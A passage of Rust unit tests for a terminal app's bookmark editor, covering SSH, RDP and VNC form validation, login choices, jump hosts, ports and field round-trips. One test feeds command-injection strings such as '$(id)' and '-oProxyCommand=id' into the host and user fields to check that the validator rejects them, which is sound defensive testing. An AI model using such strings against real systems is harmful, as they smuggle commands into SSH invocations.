            "keepalive_interval",
            "agent_path",
            "cert_path",
            "proxy_host",
        ] {
            assert!(!basics_fields(&m).contains(&id), "{id}");
        }
        let mut l = FormModel::new_ssh(None);
        l.set_kind(Kind::Local);
        assert_eq!(basics_fields(&l), vec!["title", "kind", "shell"]);
        l.set_kind(Kind::Telnet);
        assert!(basics_fields(&l).is_empty(), "not split yet");
    }

    #[test]
    fn the_login_choice_decides_which_secret_rows_the_basics_show() {
        let mut m = FormModel::new_ssh(None);
        assert_eq!(auth_choice(&m), Some(AuthChoice::Automatic));
        set_auth_choice(&mut m, AuthChoice::Password);
        assert_eq!(auth_choice(&m), Some(AuthChoice::Password));
        assert_eq!(auth_rows(&m), vec!["password"]);
        set_auth_choice(&mut m, AuthChoice::KeyFile);
        assert_eq!(auth_choice(&m), Some(AuthChoice::KeyFile));
        assert_eq!(auth_rows(&m), vec!["key_path", "passphrase"]);
        set_auth_choice(&mut m, AuthChoice::Agent);
        assert_eq!(auth_choice(&m), Some(AuthChoice::Agent));
        // The agent is tried first, then the key file: the key rows are shown (A1e-3).
        assert_eq!(auth_rows(&m), vec!["key_path", "passphrase"]);
        set_auth_choice(&mut m, AuthChoice::Automatic);
        assert_eq!(m.auth, auth_entries(&default_auth_order()));
        assert!(m.use_agent);
        // A key file in play brings the passphrase row along with Automatic.
        m.key_path = "~/.ssh/id".into();
        assert_eq!(auth_rows(&m), vec!["password", "key_path", "passphrase"]);
        // A stored key file does not stop "SSH agent" from being the choice (it stays stored, unused).
        set_auth_choice(&mut m, AuthChoice::Agent);
        assert_eq!(auth_choice(&m), Some(AuthChoice::Agent));
        assert_eq!(m.key_path, "~/.ssh/id");
        assert_eq!(auth_rows(&m), vec!["key_path", "passphrase"]);
        // A custom order has no choice selected and shows the common rows.
        let mut c = FormModel::new_ssh(None);
        c.auth = auth_entries(&[AuthMethod::KeyboardInteractive, AuthMethod::Password]);
        assert_eq!(auth_choice(&c), None);
        assert_eq!(auth_rows(&c), vec!["password", "key_path"]);
    }

    /// Scrub 2 A1e-2: a password typed under Automatic or Password was still saved after the
    /// choice changed to Key file or SSH agent, and a stored one could not be removed any more.
    #[test]
    fn a_secret_row_that_is_not_shown_holds_nothing_and_a_saved_one_stays_shown() {
        let mut m = FormModel::new_ssh(None);
        set_auth_choice(&mut m, AuthChoice::KeyFile);
        let rows = auth_rows_for(&m, false, false);
        assert_eq!(rows, vec!["key_path", "passphrase"]);
        // Typed text in the hidden password row is dropped; a typed passphrase stays.
        assert_eq!(secrets_hidden_by(&rows, true, true), (true, false));
        assert!(
            hidden_secrets_toast(true, false)
                .unwrap()
                .contains("password")
        );
        assert!(
            hidden_secrets_toast(false, true)
                .unwrap()
                .contains("passphrase")
        );
        assert!(hidden_secrets_toast(false, false).is_none());
        assert_eq!(secrets_hidden_by(&rows, false, false), (false, false));
        // A saved password keeps its row (and its Remove switch) under any choice.
        let rows = auth_rows_for(&m, true, false);
        assert_eq!(rows, vec!["password", "key_path", "passphrase"]);
        assert_eq!(secrets_hidden_by(&rows, true, false), (false, false));
        // A saved passphrase keeps its row under Password, where no key is used.
        set_auth_choice(&mut m, AuthChoice::Password);
        assert_eq!(auth_rows_for(&m, false, false), vec!["password"]);
        assert_eq!(
            auth_rows_for(&m, false, true),
            vec!["password", "passphrase"]
        );
    }

    /// Scrub 2 B3-10: one saved bookmark as the jump host is edited in Basics; anything else
    /// (a typed host, several hops) stays under Advanced.
    #[test]
    fn the_jump_host_row_in_basics_covers_exactly_the_one_saved_hop_case() {
        assert_eq!(via_row(&[]), ViaRow::None);
        assert_eq!(via_row(&[HopForm::new_ref()]), ViaRow::One);
        assert_eq!(via_row(&[HopForm::new_inline()]), ViaRow::Many);
        assert_eq!(
            via_row(&[HopForm::new_ref(), HopForm::new_ref()]),
            ViaRow::Many
        );
    }

    #[test]
    fn only_a_truly_custom_order_is_called_custom() {
        let mut m = FormModel::new_ssh(None);
        assert!(!auth_is_custom(&m));
        // The default order with the agent switched off: no choice, but not custom either.
        m.use_agent = false;
        assert_eq!(auth_choice(&m), None);
        assert!(!auth_is_custom(&m));
        m.auth = auth_entries(&[AuthMethod::KeyboardInteractive, AuthMethod::Password]);
        assert!(auth_is_custom(&m));
    }

    #[test]
    fn choosing_the_choice_already_selected_does_not_rewrite_the_stored_order() {
        let mut m = FormModel::new_ssh(None);
        // Password first, then the key method, switched off: the choice is Password.
        m.auth = vec![
            (AuthMethod::Password, true),
            (AuthMethod::PublicKey, false),
            (AuthMethod::KeyboardInteractive, false),
        ];
        m.use_agent = false;
        assert_eq!(auth_choice(&m), Some(AuthChoice::Password));
        let before = m.auth.clone();
        set_auth_choice(&mut m, AuthChoice::Password);
        assert_eq!(m.auth, before);
        set_auth_choice(&mut m, AuthChoice::Automatic);
        assert_eq!(auth_choice(&m), Some(AuthChoice::Automatic));
    }

    #[test]
    fn key_file_needs_a_key_path() {
        let mut m = ssh_model();
        set_auth_choice(&mut m, AuthChoice::KeyFile);
        let e = validate_form(&m);
        let k = e.iter().find(|x| x.id == "key_path").expect("error");
        assert_eq!(k.message, "Choose a key file.");
        m.key_path = "~/.ssh/id".into();
        assert!(!has(&validate_form(&m), "key_path"));
        // Other choices do not need one.
        m.key_path.clear();
        set_auth_choice(&mut m, AuthChoice::Agent);
        assert!(!has(&validate_form(&m), "key_path"));
    }

    #[test]
    fn choosing_a_login_keeps_the_key_file_certificate_agent_socket_and_other_methods_listed() {
        let mut m = FormModel::new_ssh(None);
        m.key_path = "k".into();
        m.cert_path = "c".into();
        m.agent_path = "a".into();
        set_auth_choice(&mut m, AuthChoice::Password);
        assert_eq!(
            (
                m.key_path.as_str(),
                m.cert_path.as_str(),
                m.agent_path.as_str()
            ),
            ("k", "c", "a")
        );
        assert_eq!(m.auth.len(), ALL_AUTH.len(), "off methods stay in the list");
        assert_eq!(auth_order(&m.auth), vec![AuthMethod::Password]);
    }

    #[test]
    fn a_closed_section_summarises_what_is_set_inside() {
        let mut m = FormModel::new_ssh(None);
        for f in [Fold::Details, Fold::Appearance, Fold::Advanced] {
            assert_eq!(fold_summary(f, &m).as_deref(), Some("defaults"), "{f:?}");
        }
        assert_eq!(fold_summary(Fold::Jumps, &m).as_deref(), Some("none"));
        let mut hop = HopForm::new_inline();
        hop.host = "bastion".into();
        m.jumps.push(hop);
        m.forwards.push(FwdForm::new());
        m.forwards.push(FwdForm::new());
        assert_eq!(
            fold_summary(Fold::Advanced, &m).as_deref(),
            Some("Jump host: bastion \u{b7} 2 forwards")
        );
        m.jumps.push(HopForm::new_inline());
        assert_eq!(fold_summary(Fold::Jumps, &m).as_deref(), Some("2 hosts"));
        m.keepalive_interval = "30".into();
        m.legacy = true;
        m.term = "xterm".into();
        m.env.push(("A".into(), "1".into()));
        m.env.push((" ".into(), "ignored".into()));
        assert_eq!(
            fold_summary(Fold::Advanced, &m).as_deref(),
            Some(
                "2 jump hosts \u{b7} 2 forwards \u{b7} keepalive 30s \u{b7} legacy algorithms \u{b7} terminal xterm \u{b7} 1 variable"
            )
        );
        m.color = "#3b82f6".into();
        m.tags = "a, b, ,".into();
        m.group_id = Some("g".into());
        assert_eq!(
            fold_summary(Fold::Details, &m).as_deref(),
            Some("group \u{b7} colour tag \u{b7} 2 tags")
        );
        m.font_family = "Fira Code".into();
        m.font_size = "14".into();
        assert_eq!(
            fold_summary(Fold::Appearance, &m).as_deref(),
            Some("Fira Code \u{b7} size 14")
        );
        let mut l = FormModel::new_ssh(None);
        l.set_kind(Kind::Local);
        l.args = vec!["-l".into()];
        l.start_dir = "/tmp".into();
        assert_eq!(
            fold_summary(Fold::Advanced, &l).as_deref(),
            Some("arguments \u{b7} start directory")
        );
        // Under a custom login the summary says so.
        let mut c = FormModel::new_ssh(None);
        c.auth = auth_entries(&[AuthMethod::KeyboardInteractive]);
        assert_eq!(
            fold_summary(Fold::Advanced, &c).as_deref(),
            Some("custom login order")
        );
    }

    #[test]
    fn the_terminal_choices_include_the_default_a_new_bookmark_sends() {
        assert!(TERM_CHOICES.contains(&"xterm-256color"));
        assert!(
            TERM_CHOICES
                .iter()
                .all(|t| !t.is_empty() && t.chars().all(|c| c.is_ascii_alphanumeric() || c == '-'))
        );
    }

    #[test]
    fn untouched_fields_are_not_judged_until_save_or_test_is_pressed() {
        let errs = vec![err("host", "Enter a host name."), err("port", "bad port")];
        let mut touched = std::collections::HashSet::new();
        assert!(
            visible_errors(&errs, &touched, false).is_empty(),
            "a fresh form shows nothing"
        );
        touched.insert("title".to_string());
        assert!(
            visible_errors(&errs, &touched, false).is_empty(),
            "editing the title does not judge the host"
        );
        touched.insert("port".to_string());
        let v = visible_errors(&errs, &touched, false);
        assert_eq!(v.len(), 1);
        assert_eq!(v[0].id, "port");
        assert_eq!(
            visible_errors(&errs, &touched, true).len(),
            2,
            "pressing Save judges everything"
        );
    }

    fn ssh_model() -> FormModel {
        let mut m = FormModel::new_ssh(None);
        m.title = "web".into();
        m.host = "web.example.com".into();
        m.username = "deploy".into();
        m
    }

    fn has(errs: &[FieldError], id: &str) -> bool {
        errs.iter()
            .any(|e| e.id == id && e.severity == Severity::Error)
    }

    #[test]
    fn a_windows_path_in_the_arguments_keeps_its_backslashes() {
        // Scrub 2 A1e-1: the editor split a typed line with the Unix rule, so a backslash outside
        // quotes was eaten: `C:\tools\run.ps1` became `C:toolsrun.ps1`. The arguments are now a
        // list of entries (one per row in the list window) that is stored as it is.
        let args = vec![
            "-File".to_string(),
            r"C:\tools\run.ps1".to_string(),
            "a b".to_string(),
            String::new(),
        ];
        let mut b = Bookmark::new("sh", Session::Local(LocalSession::default()));
        if let Session::Local(l) = &mut b.session {
            l.args = args.clone();
        }
        let m = FormModel::from_bookmark(&b);
        assert_eq!(m.args, args);
        let mut b2 = Bookmark::new("sh", Session::Local(LocalSession::default()));
        m.apply_to(&mut b2);
        match &b2.session {
            Session::Local(l) => assert_eq!(l.args, args),
            _ => panic!("not local"),
        }
    }
    #[test]
    fn local_round_trip_keeps_extra_and_fields() {
        let mut b = Bookmark::new("sh", Session::Local(LocalSession::default()));
        if let Session::Local(l) = &mut b.session {
            l.shell = Some("/bin/zsh".into());
            l.args = vec!["-l".into(), "a b".into()];
            l.start_directory = Some("/tmp".into());
            l.startup_input = Some("ls".into());
            l.env.insert("A".into(), "1".into());
            l.extra.insert("future".into(), json!(7));
        }
        b.extra.insert("top".into(), json!("keep"));
        let m = FormModel::from_bookmark(&b);
        assert_eq!(m.kind, Kind::Local);
        assert_eq!(m.args, vec!["-l".to_string(), "a b".to_string()]);
        let mut b2 = b.clone();
        m.apply_to(&mut b2);
        assert_eq!(b2, b);
        let mut m2 = m.clone();
        m2.shell = String::new();
        m2.env.push(("B".into(), "2".into()));
        m2.apply_to(&mut b2);
        match &b2.session {
            Session::Local(l) => {
                assert_eq!(l.shell, None);
                assert_eq!(l.env.len(), 2);
                assert_eq!(l.extra.get("future"), Some(&json!(7)));
            }
            _ => panic!("kind changed"),
        }
        assert_eq!(b2.extra.get("top"), Some(&json!("keep")));
    }

    fn full_ssh() -> Bookmark {
        let mut b = Bookmark::ssh("prod", "prod.example.com", "root");
        b.color = Some("#3b82f6".into());
        b.description = "the box".into();
        b.tags = vec!["a".into(), "b".into()];
        b.set_override("theme_id", Some(json!("builtin:nord")));
        b.set_override("font_family", Some(json!("Fira Code")));
        b.set_override("font_size", Some(json!(15.5)));
        b.extra.insert("bk".into(), json!(1));
        if let Session::Ssh(s) = &mut b.session {
            s.port = 2222;
            s.auth_order = vec![AuthMethod::Password, AuthMethod::PublicKey];
            s.key_path = Some("/k/id".into());
            s.certificate_path = Some("/k/id-cert.pub".into());
            s.use_agent = false;
            s.agent_path = Some("/run/agent".into());
            s.jump_chain = vec![
                JumpHost::Bookmark {
                    bookmark_id: "other".into(),
                },
                JumpHost::Inline(InlineHost {
                    id: "hop-1".into(),
                    host: "jump".into(),
                    port: 2200,
                    username: "j".into(),
                    auth_order: vec![AuthMethod::Password],
                    key_path: Some("/k/j".into()),
                    use_agent: false,
                    extra: serde_json::from_value(json!({"hopfuture": true})).unwrap(),
                }),
            ];
            s.proxy = Some(Proxy::Http {
                host: "proxy".into(),
                port: 3128,
                username: Some("pu".into()),
            });
            s.keepalive_interval_secs = Some(20);
            s.keepalive_max = Some(5);
            s.legacy_algorithms = true;
            s.start_directory = Some("/srv".into());
            s.startup_input = Some("top".into());
            s.env.insert("LANG".into(), "C".into());
            s.term = "vt100".into();
            s.forwards = vec![
                PortForward::Local {
                    name: "db".into(),
                    bind_host: None,
                    bind_port: 5432,
                    dest_host: "db".into(),
                    dest_port: 5432,
                },
                PortForward::Dynamic {
                    name: "socks".into(),
                    bind_host: Some("0.0.0.0".into()),
                    bind_port: 1080,
                },
                PortForward::Remote {
                    name: String::new(),
                    bind_host: Some("localhost".into()),
                    bind_port: 9000,
                    dest_host: "127.0.0.1".into(),
                    dest_port: 80,
                },
            ];
            s.extra.insert("sfuture".into(), json!("x"));
        }
        b
    }

    #[test]
    fn ssh_with_every_field_round_trips_unchanged() {
        let b = full_ssh();
        let m = FormModel::from_bookmark(&b);
        assert_eq!(m.kind, Kind::Ssh);
        assert_eq!(m.port, "2222");
        assert_eq!(m.forwards[0].bind_host, "", "loopback shows as empty");
        assert_eq!(m.forwards[1].bind_host, "0.0.0.0");
        assert_eq!(
            m.forwards[2].bind_host, "localhost",
            "an explicit loopback spelling is kept as typed"
        );
        assert_eq!(m.jumps[1].id, "hop-1", "inline hop ids are kept");
        let mut b2 = b.clone();
        m.apply_to(&mut b2);
        assert_eq!(b2, b);
        assert!(
            validate_form(&m)
                .iter()
                .all(|e| e.severity == Severity::Warning)
        );
    }

    #[test]
    fn editing_one_field_changes_only_that_field() {
        let b = full_ssh();
        let mut m = FormModel::from_bookmark(&b);
        m.host = "new.example.com".into();
        m.jumps.remove(0);
        m.forwards[0].dest_port = "6000".into();
        let mut b2 = b.clone();
        m.apply_to(&mut b2);
        let Session::Ssh(s) = &b2.session else {
            panic!()
        };
        assert_eq!(s.host, "new.example.com");
        assert_eq!(s.jump_chain.len(), 1);
        match &s.jump_chain[0] {
            JumpHost::Inline(h) => {
                assert_eq!(h.id, "hop-1");
                assert_eq!(h.extra.get("hopfuture"), Some(&json!(true)));
            }
            _ => panic!(),
        }
        assert!(matches!(
            &s.forwards[0],
            PortForward::Local {
                dest_port: 6000,
                ..
            }
        ));
        assert_eq!(s.extra.get("sfuture"), Some(&json!("x")));
        assert_eq!(b2.extra.get("bk"), Some(&json!(1)));
    }

    #[test]
    fn unknown_kinds_are_never_rewritten() {
        let v = json!({
            "id": "x", "title": "spice box", "session": {"type": "spice", "host": "h", "port": 5900, "username": "u", "newfield": 1}
        });
        let b: Bookmark = serde_json::from_value(v).unwrap();
        let m = FormModel::from_bookmark(&b);
        assert_eq!(m.kind, Kind::Other("spice".into()));
        assert!(matches!(b.session, Session::Unknown(_)));
        assert!(
            m.other_info
                .contains(&("Host".to_string(), "h".to_string()))
        );
        assert!(
            m.other_info
                .contains(&("Port".to_string(), "5900".to_string()))
        );
        let mut b2 = b.clone();
        let mut m2 = m.clone();
        m2.title = "changed".into();
        m2.apply_to(&mut b2);
        assert_eq!(b2, b);
        assert!(validate_form(&m2).is_empty());
        let unknown: Bookmark = serde_json::from_value(
            json!({"id": "y", "title": "t", "session": {"type": "quantum", "host": "q"}}),
        )
        .unwrap();
        assert_eq!(
            FormModel::from_bookmark(&unknown).kind,
            Kind::Other("quantum".into())
        );
    }

    #[test]
    fn rdp_and_vnc_form_round_trip_and_validation() {
        let mut rdp = Bookmark::rdp("win", "win.example", "alice");
        if let Session::Rdp(ref mut s) = rdp.session {
            s.domain = Some("CORP".into());
            s.width = 1920;
            s.height = 1080;
            s.view_only = true;
            s.scale_to_fit = false;
            s.tls_accept_self_signed = true;
            s.security_mode = RdpSecurityMode::NlaOnly;
            s.clipboard_mode = RdpClipboardMode::Bidirectional;
            s.dynamic_resize = false;
            s.extra.insert("future".into(), json!(42));
        }
        let mut m = FormModel::from_bookmark(&rdp);
        assert_eq!(m.kind, Kind::Rdp);
        assert!(validate_form(&m).is_empty());
        let mut rdp2 = rdp.clone();
        m.apply_to(&mut rdp2);
        assert_eq!(rdp2, rdp);

        m.rdp_width = "4096".into();
        m.rdp_height = "4096".into();
        assert!(has(&validate_form(&m), "rdp_height"));

        let vnc = Bookmark::vnc("mac", "mac.example");
        let mut mv = FormModel::from_bookmark(&vnc);
        assert_eq!(mv.kind, Kind::Vnc);
        assert_eq!(mv.port, "5900");
        assert!(validate_form(&mv).is_empty());
        mv.set_kind(Kind::Rdp);
        assert_eq!(mv.port, "3389");
        mv.set_kind(Kind::Vnc);
        assert_eq!(mv.port, "5900");
    }

    #[test]
    fn vnc_form_keeps_user_name_and_tls_choice() {
        let mut vnc = Bookmark::vnc("lab", "lab.example");
        if let Session::Vnc(ref mut s) = vnc.session {
            s.username = "alice".into();
            s.tls_accept_self_signed = true;
        }
        let mut m = FormModel::from_bookmark(&vnc);
        assert!(m.rdp_tls_accept_self_signed);
        assert_eq!(m.username, "alice");
        let mut saved = vnc.clone();
        m.apply_to(&mut saved);
        assert_eq!(saved, vnc);
        m.rdp_tls_accept_self_signed = false;
        m.apply_to(&mut saved);
        assert!(matches!(&saved.session, Session::Vnc(v) if !v.tls_accept_self_signed));
        // An old record without the key reads as off, and off is not written.
        let json = serde_json::to_value(&saved.session).unwrap();
        assert!(json.get("tls_accept_self_signed").is_none(), "{json}");
    }

    #[test]
    fn vnc_form_round_trips_quality_and_dynamic_resize() {
        use nekoterm_core::remote_desktop::VncQuality;

        let vnc = Bookmark::vnc("lab", "lab.example");
        let orig = FormModel::from_bookmark(&vnc);
        assert_eq!(orig.vnc_quality, VncQuality::High);
        assert!(!orig.vnc_dynamic_resize);

        let mut saved = vnc.clone();
        orig.apply_to(&mut saved);
        assert!(
            matches!(&saved.session, Session::Vnc(v) if v.quality.is_empty() && !v.dynamic_resize)
        );
        let json = serde_json::to_value(&saved.session).unwrap();
        assert!(json.get("quality").is_none(), "{json}");
        assert!(json.get("dynamic_resize").is_none(), "{json}");

        for (q, stored) in [
            (VncQuality::Lossless, "lossless"),
            (VncQuality::Medium, "medium"),
            (VncQuality::Low, "low"),
            (VncQuality::High, ""),
        ] {
            let mut m = orig.clone();
            m.vnc_quality = q;
            m.vnc_dynamic_resize = q != VncQuality::High;
            if q != VncQuality::High {
                assert_ne!(m, orig);
            }
            let mut b = vnc.clone();
            m.apply_to(&mut b);
            match &b.session {
                Session::Vnc(v) => {
                    assert_eq!(v.quality, stored);
                    assert_eq!(v.dynamic_resize, q != VncQuality::High);
                }
                other => panic!("expected VNC session, got {other:?}"),
            }
            let reloaded = FormModel::from_bookmark(&b);
            assert_eq!(reloaded.vnc_quality, q);
            assert_eq!(reloaded.vnc_dynamic_resize, q != VncQuality::High);
        }

        // Lenient load for stored "high" or unknown future values.
        for raw in ["high", "HIGH", "future-mode"] {
            let mut b = vnc.clone();
            if let Session::Vnc(ref mut v) = b.session {
                v.quality = raw.into();
            }
            assert_eq!(FormModel::from_bookmark(&b).vnc_quality, VncQuality::High);
        }
    }

    #[test]
    fn rdp_form_round_trips_gfx_option_and_tracks_dirty() {
        use crate::remote_desktop_view::DEFAULT_RDP_GFX;

        let rdp = Bookmark::rdp("win", "win.example", "alice");
        let orig = FormModel::from_bookmark(&rdp);
        assert_eq!(orig.rdp_gfx, None);

        // Saving untouched keeps gfx as None and omits the key from JSON.
        let mut saved = rdp.clone();
        orig.apply_to(&mut saved);
        assert!(matches!(&saved.session, Session::Rdp(r) if r.gfx.is_none()));
        let json = serde_json::to_value(&saved.session).unwrap();
        assert!(json.get("gfx").is_none(), "{json}");
        assert!(!orig.differs_from(&FormModel::from_bookmark(&saved)));

        // First toggle from None sets Some(!DEFAULT_RDP_GFX) (Some(true)) and marks dirty.
        let mut m = orig.clone();
        m.rdp_gfx = Some(!m.rdp_gfx.unwrap_or(DEFAULT_RDP_GFX));
        assert_eq!(m.rdp_gfx, Some(!DEFAULT_RDP_GFX));
        assert!(m.differs_from(&orig));
        let mut b_on = rdp.clone();
        m.apply_to(&mut b_on);
        assert!(matches!(&b_on.session, Session::Rdp(r) if r.gfx == Some(!DEFAULT_RDP_GFX)));
        let reloaded_on = FormModel::from_bookmark(&b_on);
        assert_eq!(reloaded_on.rdp_gfx, Some(!DEFAULT_RDP_GFX));

        // Second toggle explicitly persists Some(DEFAULT_RDP_GFX) (Some(false)), still differing
        // from an untouched None bookmark so a future default change does not override the choice.
        m.rdp_gfx = Some(!m.rdp_gfx.unwrap_or(DEFAULT_RDP_GFX));
        assert_eq!(m.rdp_gfx, Some(DEFAULT_RDP_GFX));
        assert!(m.differs_from(&orig));
        assert!(m.differs_from(&reloaded_on));
        let mut b_off = rdp.clone();
        m.apply_to(&mut b_off);
        assert!(matches!(&b_off.session, Session::Rdp(r) if r.gfx == Some(DEFAULT_RDP_GFX)));
        let reloaded_off = FormModel::from_bookmark(&b_off);
        assert_eq!(reloaded_off.rdp_gfx, Some(DEFAULT_RDP_GFX));
        assert!(!m.differs_from(&reloaded_off));
    }

    #[test]
    fn rdp_form_round_trips_play_sound_and_clipboard_images_and_tracks_dirty() {
        let rdp = Bookmark::rdp("win", "win.example", "alice");
        let orig = FormModel::from_bookmark(&rdp);
        assert!(!orig.rdp_play_sound);
        assert!(!orig.rdp_clipboard_images);

        // Untouched bookmark omits both false defaults from JSON.
        let mut untouched = rdp.clone();
        orig.apply_to(&mut untouched);
        let json = serde_json::to_value(&untouched.session).unwrap();
        assert!(json.get("play_sound").is_none(), "{json}");
        assert!(json.get("clipboard_images").is_none(), "{json}");
        assert!(!orig.differs_from(&FormModel::from_bookmark(&untouched)));

        // Enabling play_sound marks dirty and round-trips cleanly.
        let mut m = orig.clone();
        m.rdp_play_sound = true;
        assert!(m.differs_from(&orig));
        let mut b_sound = rdp.clone();
        m.apply_to(&mut b_sound);
        assert!(matches!(&b_sound.session, Session::Rdp(r) if r.play_sound));
        let reloaded_sound = FormModel::from_bookmark(&b_sound);
        assert!(reloaded_sound.rdp_play_sound);
        assert!(!m.differs_from(&reloaded_sound));

        // Enabling clipboard_images with Manual mode marks dirty and round-trips cleanly.
        m.rdp_clipboard_mode = RdpClipboardMode::Manual;
        m.rdp_clipboard_images = true;
        assert!(m.differs_from(&reloaded_sound));
        let mut b_img = rdp.clone();
        m.apply_to(&mut b_img);
        assert!(matches!(
            &b_img.session,
            Session::Rdp(r) if r.clipboard_mode == RdpClipboardMode::Manual && r.clipboard_images
        ));
        let reloaded_img = FormModel::from_bookmark(&b_img);
        assert!(reloaded_img.rdp_clipboard_images);
        assert!(!m.differs_from(&reloaded_img));

        // Switching clipboard mode back to Off never persists a hidden clipboard_images: true.
        m.rdp_clipboard_mode = RdpClipboardMode::Off;
        let mut b_off = rdp.clone();
        m.apply_to(&mut b_off);
        assert!(matches!(
            &b_off.session,
            Session::Rdp(r) if r.clipboard_mode == RdpClipboardMode::Off && !r.clipboard_images
        ));
    }

    #[test]
    fn switching_kind_builds_a_fresh_session_but_keeps_common_fields() {
        let b = full_ssh();
        let mut m = FormModel::from_bookmark(&b);
        m.kind = Kind::Local;
        m.shell = "/bin/sh".into();
        let mut b2 = b.clone();
        m.apply_to(&mut b2);
        assert!(matches!(&b2.session, Session::Local(l) if l.shell.as_deref() == Some("/bin/sh")));
        assert_eq!(b2.color, b.color);
        assert_eq!(b2.override_f64("font_size"), Some(15.5));
    }

    #[test]
    fn text_ids_round_trip_through_get_and_set() {
        let mut m = FormModel::from_bookmark(&full_ssh());
        m.env.push(("K".into(), "V".into()));
        for id in m.text_ids() {
            let t = m
                .get_text(&id)
                .unwrap_or_else(|| panic!("no text for {id}"));
            let mut m2 = m.clone();
            m2.set_text(&id, "zz");
            assert_eq!(m2.get_text(&id).as_deref(), Some("zz"), "{id}");
            m2.set_text(&id, &t);
            assert_eq!(m2, m, "{id}");
        }
        assert_eq!(m.get_text("jump.9.host"), None);
        assert_eq!(m.get_text("nonsense"), None);
    }

    #[test]
    fn new_form_needs_title_host_and_user() {
        let m = FormModel::new_ssh(Some("g".into()));
        let e = validate_form(&m);
        assert!(has(&e, "title") && has(&e, "host") && has(&e, "user"));
        assert_eq!(m.group_id.as_deref(), Some("g"));
        assert!(!has(&validate_form(&ssh_model()), "host"));
        assert!(!has_blocking(&validate_form(&ssh_model())));
    }

    #[test]
    fn host_and_user_rules_follow_the_ssh_core() {
        for bad in ["x;touch /tmp/p;", "a b", "-oProxyCommand=id", "$(id)"] {
            let mut m = ssh_model();
            m.host = bad.into();
            assert!(has(&validate_form(&m), "host"), "{bad}");
            let mut m = ssh_model();
            m.username = bad.into();
            assert!(has(&validate_form(&m), "user"), "{bad}");
        }
        let mut m = ssh_model();
        m.host = "[::1]".into();
        assert!(has(&validate_form(&m), "host"));
        m.host = "fe80::1%eth0".into();
        assert!(!has(&validate_form(&m), "host"));
        m.username = "DOMAIN\\user".into();
        assert!(!has(&validate_form(&m), "user"));
    }

    /// Scrub 2 B3-14: a new SSH bookmark's port is empty (22 is the placeholder), so typing a
    /// port replaces it; an empty port is saved as 22.
    #[test]
    fn a_new_ssh_bookmarks_port_is_empty_and_means_22() {
        let mut m = FormModel::new_ssh(None);
        assert_eq!(m.port, "");
        m.host = "h.example".into();
        m.username = "u".into();
        assert!(!has(&validate_form(&m), "port"));
        let mut b = Bookmark::new("t", Session::Ssh(SshSession::default()));
        m.apply_to(&mut b);
        match &b.session {
            Session::Ssh(s) => assert_eq!(s.port, 22),
            _ => panic!("not ssh"),
        }
        // Telnet and back: the SSH port goes back to the placeholder, not to typed text.
        m.set_kind(Kind::Telnet);
        assert_eq!(m.port, "23");
        m.set_kind(Kind::Ssh);
        assert_eq!(m.port, "");
        // A stored bookmark shows its stored port, 22 included.
        let b = Bookmark::new("t", Session::Ssh(SshSession::default()));
        assert_eq!(FormModel::from_bookmark(&b).port, "22");
        // "Save as bookmark" from a quick connect: 22 is the placeholder, another port stays.
        assert_eq!(FormModel::from_prefill(&b).port, "");
        let mut odd = Bookmark::new("t", Session::Ssh(SshSession::default()));
        if let Session::Ssh(s) = &mut odd.session {
            s.port = 2200;
        }
        assert_eq!(FormModel::from_prefill(&odd).port, "2200");
    }

    /// Scrub 2 F13: a new inline jump host's port is empty with 22 as the placeholder, an empty
    /// port is valid and is saved as 22, and a stored hop shows its stored port.
    #[test]
    fn a_new_inline_jump_hosts_port_is_empty_and_means_22() {
        let mut m = FormModel::new_ssh(None);
        m.host = "h.example".into();
        m.username = "u".into();
        m.jumps.push(HopForm::new_inline());
        assert_eq!(m.jumps[0].port, "");
        m.jumps[0].host = "j".into();
        m.jumps[0].user = "me".into();
        assert!(!has(&validate_form(&m), "jump.0.port"));
        assert_eq!(
            crate::editor::BookmarkEditor::placeholder("jump.0.port"),
            "22"
        );
        let mut b = Bookmark::new("t", Session::Ssh(SshSession::default()));
        m.apply_to(&mut b);
        match &b.session {
            Session::Ssh(s) => match &s.jump_chain[0] {
                JumpHost::Inline(h) => assert_eq!(h.port, 22),
                _ => panic!("not inline"),
            },
            _ => panic!("not ssh"),
        }
        let shown = FormModel::from_bookmark(&b);
        assert_eq!(
            shown.jumps[0].port, "22",
            "a stored hop shows its stored port"
        );
    }

    /// An empty port and 22 are the same, for the main port and for jump hosts: a form that shows
    /// the placeholder does not differ from the bookmark read back after a save.
    #[test]
    fn an_empty_port_and_22_are_not_a_difference() {
        let mut m = FormModel::new_ssh(None);
        m.host = "h".into();
        m.username = "u".into();
        let mut hop = HopForm::new_inline();
        hop.host = "j".into();
        hop.user = "me".into();
        m.jumps.push(hop);
        let mut b = Bookmark::new("t", Session::Ssh(SshSession::default()));
        m.apply_to(&mut b);
        let stored = FormModel::from_bookmark(&b);
        assert_eq!(stored.port, "22");
        assert_eq!(stored.jumps[0].port, "22");
        assert!(m.jumps[0].port.is_empty() && m.port.is_empty());
        assert!(!m.differs_from(&stored), "{m:?} vs {stored:?}");
        let mut other = stored.clone();
        other.jumps[0].port = "2222".into();
        assert!(m.differs_from(&other), "a real port is a difference");
    }

    #[test]
    fn port_rules() {
        for (p, bad) in [
            ("22", false),
            ("65535", false),
            ("0", true),
            ("65536", true),
            ("", false), // empty is the usual port (22), shown as a placeholder
            ("x", true),
            ("-1", true),
        ] {
            let mut m = ssh_model();
            m.port = p.into();
            assert_eq!(has(&validate_form(&m), "port"), bad, "{p:?}");
        }
    }

    #[test]
    fn auth_needs_something_enabled() {
        let mut m = ssh_model();
        m.auth = auth_entries(&[]);
        m.use_agent = false;
        assert!(has(&validate_form(&m), "auth"));
        m.use_agent = true;
        assert!(!has(&validate_form(&m), "auth"));
        assert_eq!(
            auth_order(&auth_entries(&[AuthMethod::Password])),
            vec![AuthMethod::Password]
        );
        assert_eq!(auth_entries(&[AuthMethod::Password]).len(), 3);
    }

    #[test]
    fn proxy_is_one_choice_so_it_cannot_conflict() {
        let mut m = ssh_model();
        m.proxy = ProxyChoice::Command;
        assert!(
            has(&validate_form(&m), "proxy_command"),
            "a command proxy needs a command"
        );
        m.proxy_command = "nc %h %p".into();
        assert!(!has_blocking(&validate_form(&m)));
        m.proxy = ProxyChoice::Socks5;
        m.proxy_host = "p".into();
        assert!(
            !has_blocking(&validate_form(&m)),
            "the command text is ignored for a network proxy"
        );
        m.proxy_host.clear();
        assert!(has(&validate_form(&m), "proxy_host"));
        // Applying: exactly one proxy value is stored.
        let mut b = Bookmark::ssh("t", "h", "u");
        m.proxy_host = "p".into();
        m.apply_to(&mut b);
        assert!(
            matches!(&b.session, Session::Ssh(s) if matches!(&s.proxy, Some(Proxy::Socks5 { host, .. }) if host == "p"))
        );
        m.proxy = ProxyChoice::Command;
